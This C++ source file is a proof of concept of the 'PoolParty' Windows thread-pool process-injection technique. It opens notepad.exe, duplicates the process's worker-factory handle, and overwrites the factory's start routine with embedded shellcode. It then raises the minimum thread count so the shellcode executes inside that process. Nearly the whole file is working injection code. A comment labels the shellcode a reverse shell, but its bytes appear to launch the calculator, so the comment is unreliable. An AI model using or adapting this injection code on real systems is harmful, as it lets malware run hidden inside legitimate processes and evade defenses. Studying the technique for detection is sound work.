/*
 * Worker Factory Start Routine Overwrite
 *
 * Based on: https://www.safebreach.com/blog/process-injection-using-windows-thread-pools/
 * Original repo: https://github.com/SafeBreach-Labs/PoolParty
 * Author of technique: Alon Leviev (@_0xDeku), Black Hat EU 2023
 */

#include <Windows.h>
#include <winternl.h>
#include <stdio.h>
#include <iostream>
#include <TlHelp32.h>

#define SystemHandleInformation 16

#define WORKER_FACTORY_RELEASE_WORKER 0x0001
#define WORKER_FACTORY_WAIT 0x0002
#define WORKER_FACTORY_SET_INFORMATION 0x0004
#define WORKER_FACTORY_QUERY_INFORMATION 0x0008
#define WORKER_FACTORY_READY_WORKER 0x0010
#define WORKER_FACTORY_SHUTDOWN 0x0020

#define WORKER_FACTORY_ALL_ACCESS ( \
       STANDARD_RIGHTS_REQUIRED | \
       WORKER_FACTORY_RELEASE_WORKER | \
       WORKER_FACTORY_WAIT | \
       WORKER_FACTORY_SET_INFORMATION | \
       WORKER_FACTORY_QUERY_INFORMATION | \
       WORKER_FACTORY_READY_WORKER | \
       WORKER_FACTORY_SHUTDOWN \
)

typedef struct _SYSTEM_HANDLE_TABLE_ENTRY_INFO {
    USHORT UniqueProcessId;
    USHORT CreatorBackTraceIndex;
    UCHAR  ObjectTypeIndex;
    UCHAR  HandleAttributes;
    USHORT HandleValue;
    PVOID  Object;
    ULONG  GrantedAccess;
} SYSTEM_HANDLE_TABLE_ENTRY_INFO, * PSYSTEM_HANDLE_TABLE_ENTRY_INFO;

typedef struct _SYSTEM_HANDLE_INFORMATION {
    ULONG NumberOfHandles;
    SYSTEM_HANDLE_TABLE_ENTRY_INFO Handles[ANYSIZE_ARRAY];
} SYSTEM_HANDLE_INFORMATION, * PSYSTEM_HANDLE_INFORMATION;

typedef enum _WORKERFACTORYINFOCLASS {
    WorkerFactoryTimeout = 0,
    WorkerFactoryRetryTimeout = 1,
    WorkerFactoryIdleTimeout = 2,
    WorkerFactoryBindingCount = 3,
    WorkerFactoryThreadMinimum = 4,  // used to trigger new worker thread
    WorkerFactoryThreadMaximum = 5,
    WorkerFactoryPaused = 6,
    WorkerFactoryBasicInformation = 7,  // used to read StartRoutine + thread count
    WorkerFactoryAdjustThreadGoal = 8,
    WorkerFactoryCallbackType = 9,
    WorkerFactoryStackInformation = 10,
    WorkerFactoryThreadBasePriority = 11,
    WorkerFactoryTimeoutWaiters = 12,
    WorkerFactoryFlags = 13,
    WorkerFactoryWorkerCount = 14,
    MaxWorkerFactoryInfoClass = 15
} WORKERFACTORYINFOCLASS;

typedef struct _WORKER_FACTORY_BASIC_INFORMATION {
    LARGE_INTEGER Timeout;
    LARGE_INTEGER RetryTimeout;
    LARGE_INTEGER IdleTimeout;
    BOOLEAN       Paused;
    BOOLEAN       TimerSet;
    BOOLEAN       QueuedToExWorker;
    BOOLEAN       MayCreate;
    BOOLEAN       CreateInProgress;
    BOOLEAN       InsertedIntoQueue;
    BOOLEAN       Shutdown;
    ULONG         BindingCount;
    ULONG         ThreadMinimum;
    ULONG         ThreadMaximum;
    ULONG         PendingWorkerCount;
    ULONG         WaitingWorkerCount;
    ULONG         TotalWorkerCount;
    ULONG         ReleaseCount;
    LONGLONG      InfiniteWaitGoal;
    PVOID         StartRoutine;     // <-- address of start routine in target VA space
    PVOID         StartParameter;   // pointer to TP_POOL (used by other variants)
    HANDLE        ProcessId;
    SIZE_T        StackReserve;
    SIZE_T        StackCommit;
    NTSTATUS      LastThreadCreationStatus;
} WORKER_FACTORY_BASIC_INFORMATION, * PWORKER_FACTORY_BASIC_INFORMATION;

typedef NTSTATUS(NTAPI* fnNtQuerySystemInformation)(
    ULONG  SystemInformationClass,
    PVOID  SystemInformation,
    ULONG  SystemInformationLength,
    PULONG ReturnLength);

typedef NTSTATUS(NTAPI* fnNtQueryInformationWorkerFactory)(
    HANDLE                  WorkerFactoryHandle,
    WORKERFACTORYINFOCLASS  WorkerFactoryInformationClass,
    PVOID                   WorkerFactoryInformation,
    ULONG                   WorkerFactoryInformationLength,
    PULONG                  ReturnLength);

typedef NTSTATUS(NTAPI* fnNtSetInformationWorkerFactory)(
    HANDLE                  WorkerFactoryHandle,
    WORKERFACTORYINFOCLASS  WorkerFactoryInformationClass,
    PVOID                   WorkerFactoryInformation,
    ULONG                   WorkerFactoryInformationLength);

typedef NTSTATUS(NTAPI* pNtQueryObject)(
    HANDLE,
    OBJECT_INFORMATION_CLASS,
    PVOID,
    ULONG,
    PULONG
    );


typedef struct _OBJECT_TYPE_INFORMATION {
    UNICODE_STRING TypeName;
    ULONG TotalNumberOfObjects;
    ULONG TotalNumberOfHandles;
    // The rest is not needed for your use case
} OBJECT_TYPE_INFORMATION, * POBJECT_TYPE_INFORMATION;


// Startdust reverse shell
unsigned char g_Shellcode[] = "\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
"\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
"\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
"\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
"\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
"\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
"\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
"\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
"\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
"\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
"\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
"\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
"\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
"\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
"\x12\xe9\x57\xff\xff\xff\x5d\x48\xba\x01\x00\x00\x00\x00"
"\x00\x00\x00\x48\x8d\x8d\x01\x01\x00\x00\x41\xba\x31\x8b"
"\x6f\x87\xff\xd5\xbb\xf0\xb5\xa2\x56\x41\xba\xa6\x95\xbd"
"\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0"
"\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff"
"\xd5\x63\x61\x6c\x63\x00";

int getPIDbyProcName(const std::string& procName) {
    int pid = 0;
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) {
        return 0;
    }
    PROCESSENTRY32W pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32W);
    if (Process32FirstW(hSnap, &pe32) != FALSE) {
        std::wstring wideProcName(procName.begin(), procName.end());
        do {
            if (_wcsicmp(pe32.szExeFile, wideProcName.c_str()) == 0) {
                pid = pe32.th32ProcessID;
                break;
            }
        } while (Process32NextW(hSnap, &pe32) != FALSE);
    }

    CloseHandle(hSnap);
    return pid;
}

// Find the target process's TpWorkerFactory handle and duplicate it here.
static HANDLE HijackWorkerFactoryHandle(DWORD dwTargetPid, HANDLE hTargetProcess, fnNtQuerySystemInformation fNtQuerySystemInformation){
    ULONG ulSize = 0x20000;
    PSYSTEM_HANDLE_INFORMATION pSHI = nullptr;
    NTSTATUS status;

    do {
        ulSize *= 2;
        if (pSHI) {
            HeapFree(GetProcessHeap(), 0, pSHI);
        }
        pSHI = (PSYSTEM_HANDLE_INFORMATION)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, ulSize);
        if (!pSHI) {
            return nullptr;
        }
        status = fNtQuerySystemInformation(SystemHandleInformation, pSHI, ulSize, nullptr);
    } while (status == (NTSTATUS)0xC0000004 /*STATUS_INFO_LENGTH_MISMATCH*/);

    if (!NT_SUCCESS(status)) {
        HeapFree(GetProcessHeap(), 0, pSHI);
        printf("[error]   NtQuerySystemInformation failed: 0x%08X\n", status);
        return nullptr;
    }

    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    pNtQueryObject NtQueryObject = (pNtQueryObject)GetProcAddress(hNtdll, "NtQueryObject");

    if (!NtQueryObject) {
        printf("[-] Failed to resolve NtQueryObject\n");
        return nullptr;
    }

    HANDLE hDup = nullptr;

    for (ULONG i = 0; i < pSHI->NumberOfHandles; i++) {
        auto& e = pSHI->Handles[i];

        if (e.UniqueProcessId != (USHORT)dwTargetPid) continue;
        //if (e.GrantedAccess != WORKER_FACTORY_ALL_ACCESS) continue;

        HANDLE hDup = nullptr;

        if (DuplicateHandle(hTargetProcess, (HANDLE)(ULONG_PTR)e.HandleValue, GetCurrentProcess(), &hDup, 0, FALSE, DUPLICATE_SAME_ACCESS)) {

            ULONG size = 0;
            NtQueryObject(hDup, ObjectTypeInformation, nullptr, 0, &size);

            POBJECT_TYPE_INFORMATION pObjectTypeInformation = (POBJECT_TYPE_INFORMATION)malloc(size);

            if (pObjectTypeInformation && NT_SUCCESS(NtQueryObject(hDup, ObjectTypeInformation, pObjectTypeInformation, size, nullptr))) {

                if (pObjectTypeInformation->TypeName.Buffer && _wcsicmp(pObjectTypeInformation->TypeName.Buffer, L"TpWorkerFactory") == 0) {
                    printf("[info]    Hijacked worker factory handle from target: 0x%p\n", hDup);
                    free(pObjectTypeInformation);
                    return hDup;
                }
            }

            if (pObjectTypeInformation) free(pObjectTypeInformation);

            CloseHandle(hDup);
            hDup = nullptr;
        }
    }

    HeapFree(GetProcessHeap(), 0, pSHI);
    return hDup;
}


static bool StartRoutineModification(DWORD dwTargetPid)
{
    HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
    if (!hNtdll) { printf("[error]   ntdll.dll not found\n"); return false; }

    auto pfNtQuerySystemInformation = (fnNtQuerySystemInformation)GetProcAddress(hNtdll, "NtQuerySystemInformation");
    auto pfnNtQueryInformationWorkerFactory = (fnNtQueryInformationWorkerFactory)GetProcAddress(hNtdll, "NtQueryInformationWorkerFactory");
    auto pfnNtSetInformationWorkerFactory = (fnNtSetInformationWorkerFactory)GetProcAddress(hNtdll, "NtSetInformationWorkerFactory");

    if (!pfNtQuerySystemInformation || !pfnNtQueryInformationWorkerFactory || !pfnNtSetInformationWorkerFactory) {
        printf("[error]   Failed to resolve NT functions from ntdll\n");
        return false;
    }

    // 1. Open target
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, dwTargetPid);
    if (!hProcess) {
        printf("[error]   OpenProcess(%lu) failed: %lu\n", dwTargetPid, GetLastError());
        return false;
    }
    printf("[info]    Retrieved handle to target process: 0x%p\n", hProcess);


    // 2. Hijack the target's worker factory handle
    HANDLE hWorkerFactory = HijackWorkerFactoryHandle(dwTargetPid, hProcess, pfNtQuerySystemInformation);
    if (!hWorkerFactory) {
        printf("[error]   Could not hijack worker factory handle\n");
        CloseHandle(hProcess);
        return false;
    }

    // 3. Query basic info -> read StartRoutine address + TotalWorkerCount
    ULONG sizeReturned = 0;
    ULONG sizeReturned2 = 0;

    WORKER_FACTORY_BASIC_INFORMATION jstforFun = {};
    NTSTATUS status = pfnNtQueryInformationWorkerFactory(hWorkerFactory, WorkerFactoryBasicInformation, &jstforFun, 0, &sizeReturned);

    if (sizeReturned == 0) {
        printf("[error] Could not determine required buffer size.\n");
        return false;
    }

    //PVOID buffer = malloc(sizeReturned);
    PBYTE buffer = (PBYTE)malloc(sizeReturned);
    NTSTATUS realStatus = pfnNtQueryInformationWorkerFactory(
        hWorkerFactory,
        WorkerFactoryBasicInformation,
        buffer,
        sizeReturned,
        &sizeReturned2
    );

    WORKER_FACTORY_BASIC_INFORMATION* wfbi = (WORKER_FACTORY_BASIC_INFORMATION*)buffer;

    if (!NT_SUCCESS(realStatus)) {
        printf("[error]   NtQueryInformationWorkerFactory failed: 0x%08X\n", realStatus);
        CloseHandle(hWorkerFactory);
        CloseHandle(hProcess);
        return false;
    }

    printf("[info]    Retrieved target worker factory basic information\n");
    printf("[info]    StartRoutine in target:  0x%p\n", wfbi->StartRoutine);
    printf("[info]    TotalWorkerCount:        %lu\n", wfbi->TotalWorkerCount);

    // 4. Change memory protection at StartRoutine so we can write to it,
    //    then stomp it with our shellcode.
    DWORD dwOldProtect = 0;
    if (!VirtualProtectEx(hProcess, wfbi->StartRoutine, sizeof(g_Shellcode), PAGE_EXECUTE_READWRITE, &dwOldProtect)){
        printf("[error]   VirtualProtectEx failed: %lu\n", GetLastError());
        CloseHandle(hWorkerFactory);
        CloseHandle(hProcess);
        return false;
    }

    SIZE_T written = 0;
    if (!WriteProcessMemory(hProcess, wfbi->StartRoutine, g_Shellcode, sizeof(g_Shellcode), &written)){
        printf("[error]   WriteProcessMemory failed: %lu\n", GetLastError());
        VirtualProtectEx(hProcess, wfbi->StartRoutine, sizeof(g_Shellcode), dwOldProtect, &dwOldProtect);
        CloseHandle(hWorkerFactory);
        CloseHandle(hProcess);
        return false;
    }
    printf("[info]    Written shellcode over start routine (%zu bytes written)\n", written);

    // Restore original protection
    VirtualProtectEx(hProcess, wfbi->StartRoutine, sizeof(g_Shellcode), dwOldProtect, &dwOldProtect);

    // 5. Force the factory to spawn a new worker thread by raising ThreadMinimum
    //    The new thread starts at StartRoutine = our shellcode.
    ULONG ulNewMinimum = wfbi->TotalWorkerCount + 1;
    status = pfnNtSetInformationWorkerFactory(hWorkerFactory, WorkerFactoryThreadMinimum, &ulNewMinimum, sizeof(ulNewMinimum));

    if (!NT_SUCCESS(status)) {
        printf("[error]   NtSetInformationWorkerFactory(ThreadMinimum) failed: 0x%08X\n", status);
        CloseHandle(hWorkerFactory);
        CloseHandle(hProcess);
        return false;
    }
    printf("[info]    Set WorkerFactoryThreadMinimum to %lu - new worker spawned\n", ulNewMinimum);
    printf("[info]    Completed successfully\n");
    CloseHandle(hWorkerFactory);
    CloseHandle(hProcess);
    return true;
}

int wmain(int argc, wchar_t* argv[]){
    DWORD dwPid = getPIDbyProcName("notepad.exe");
    if (dwPid == 0) {
        printf("Process not found, exiting...");
        return 1;
    }
    printf("[info]    Starting PoolParty Variant 1 against PID: %lu\n", dwPid);
    return StartRoutineModification(dwPid) ? 0 : 1;
}